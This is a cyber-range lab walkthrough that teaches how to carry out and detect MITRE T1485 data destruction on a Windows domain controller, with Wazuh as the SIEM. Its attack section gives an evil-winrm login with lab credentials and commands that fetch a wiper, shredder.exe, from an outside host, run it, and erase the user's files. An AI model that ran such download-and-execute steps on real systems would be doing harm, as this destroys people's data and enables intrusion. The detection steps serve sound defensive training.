## **INTRODUCTION**

In this scenario, we will cover how to exploit and detect Data Destruction [T1485]. The scenario is laid out in a format where you perform the attacks and look for the logs in the SIEM.

> Adversaries may destroy data and files on specific systems or in large numbers on a network to interrupt availability to systems, services, and network resources. Data destruction is likely to render stored data irrecoverable by forensic techniques through overwriting files or data on local and remote drives.
> 
> Source_:_[_https://attack.mitre.org/techniques/T1485/_](https://attack.mitre.org/techniques/T1485/)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM to receive reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.10.115|rangeadmin|password_CR!|
|Wazuh/ELK|192.168.125.50|||

For VPN access steps, see the Rules section.

## **Accessing the SIEM (Security Event Logs)**

In this scenario, we shall be using Wazuh as a Security Information and Event Management (SIEM) utility and focusing on the Windows Event logs primarily to detect the attacks laid out from the Security Events logs.

Open the Kibana Service on the SIEM and click on the menu icon as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f5fe2aaf_wazuh01.png)

Click on Wazuh as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/6eefdb2f_wazuh02.png)

Once the dashboard loads, click on the arrow as shown below to display the Wazuh modules:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/4e5bf2a5_wazuh03.png)

Click on Security Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/fa203176_wazuh04.png)

On the Security Events dashboard, click on Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/add1f4b6_wazuh05.png)

We should be able to access the Event logs for our detection phase of each attack.

![](https://cdn.cyberranges.com/public/user/67616ab1a3907f65136f4525/a24a8038_events.png)

Since we shall be doing the attacks and looking for the logs immediately after execution, we can reduce the period to 15 minutes to lessen the number of logs. Click on the time range:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/851cea3c_wazuh07.png)

Change the period to 15 Minutes and click on Update:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f8aec6cc_wazuh08.png)

We are now ready to proceed with the attacks.

## **T1485: Data Destruction**

**ATTACK**

Access the Kali Machine via RDP, open the terminal, and type the following command to connect to the WinRM port of the target (DC01):

```
evil-winrm -i 192.168.125.25 -u rangeadmin -p 'password_CR1'
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/01eb4ad8_1.png)

Once we have PowerShell access on the target, we can look through various directories of the rangeadmin user to see the list of files stored in them. We shall start with the current working directory, the 'Documents' directory. Run the following command:

```
dir
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/ebfac6d8_01-dir_documents.png)

Several files are in the .pdf, .doc, .docx, .xls, and .xlsx formats. We can do the same for the 'Downloads' directory by issuing the following command:

```
dir ..\Downloads
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/bab9114c_03-dir_downloads.png)

For this scenario, we have a proof of concept wiper that deletes files of specific file formats within the **rangeadmin** user directory and subdirectories. It uses a technique of opening the file in write mode and using the Windows CryptoAPI it generates random data for overwriting file contents and then deleting them. This makes it difficult to recover even when using forensic techniques.

Let's download the malware on the target using the **curl** module and execute it using the following command:

```
curl http://westhost.com/shredder.exe -OutFile shredder.exe
dir
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/fa264316_04-curl.png)

With the malware on the target, we can execute it with the following command:

```
.\shredder.exe
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/21038f0e_05-shredder3.png)

From the output, we can see that files are being deleted from the target. We can run the **dir** command in the 'Documents' and 'Downloads' directories to validate that they have been deleted.

```
dir
dir ..\Downloads
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/017637c6_06-dir_documents.png)![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/d7c299c3_08-dir_downloads.png)

We can see that the files have been deleted from the target.

**DETECTION**

On the Security Events dashboard, we can see events related to file deletion right out of the box:

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/a49aa880_09-wazuh-sec-event01.png)

We can add the **syscheck.path** and the **rule.mitre.technique** to get more verbose result use the following result to see the files deleted on the system:

```
rule.description: "File deleted." 
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/d2565b47_10-wazuh-sec-event02.png)

From here we can retrieve all the events where there is file deletion and note how close the time stamps of the events are:

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/584ff28f_11-wazuh-sec-event03.png)

At around the same time we can use the Integrity Monitoring Module where we observe the file deletion events. We can navigate to this by using the Modules menu and navigating to Integrity Monitoring:

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/16f4d860_11-wazuh-integrity-01.png)

Then go to Events:

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/47162b3d_13-wazuh-integrity-02.png)

From here we can see the file deletion events:

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/9bd83680_14-wazuh-integrity-03.png)

At the same time investigating all new process creations, we will be able to see a new process for shredder.exe being created around the same time the file deletion events took place. To achieve this we need to switch back to the Security Events module and under the Events we can apply the filter below:

```
data.win.system.eventID: "1" 
```

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/641d7644_15-wazuh-event-04.png)

The file deletion process starts almost immediately after shredder.exe is executed**.**

> **Note:** The timestamp will be different in your environment so keep track of the execution of shredder.exe and subsequent file deletion events.

![](https://cdn.cyberranges.com//public/user/6797915566886647920cf00b/315a54a2_16-wazuh-event-05.png)

## **CONCLUSION**

This concludes this scenario, which examines how attackers perform Data Destruction and how one can detect it.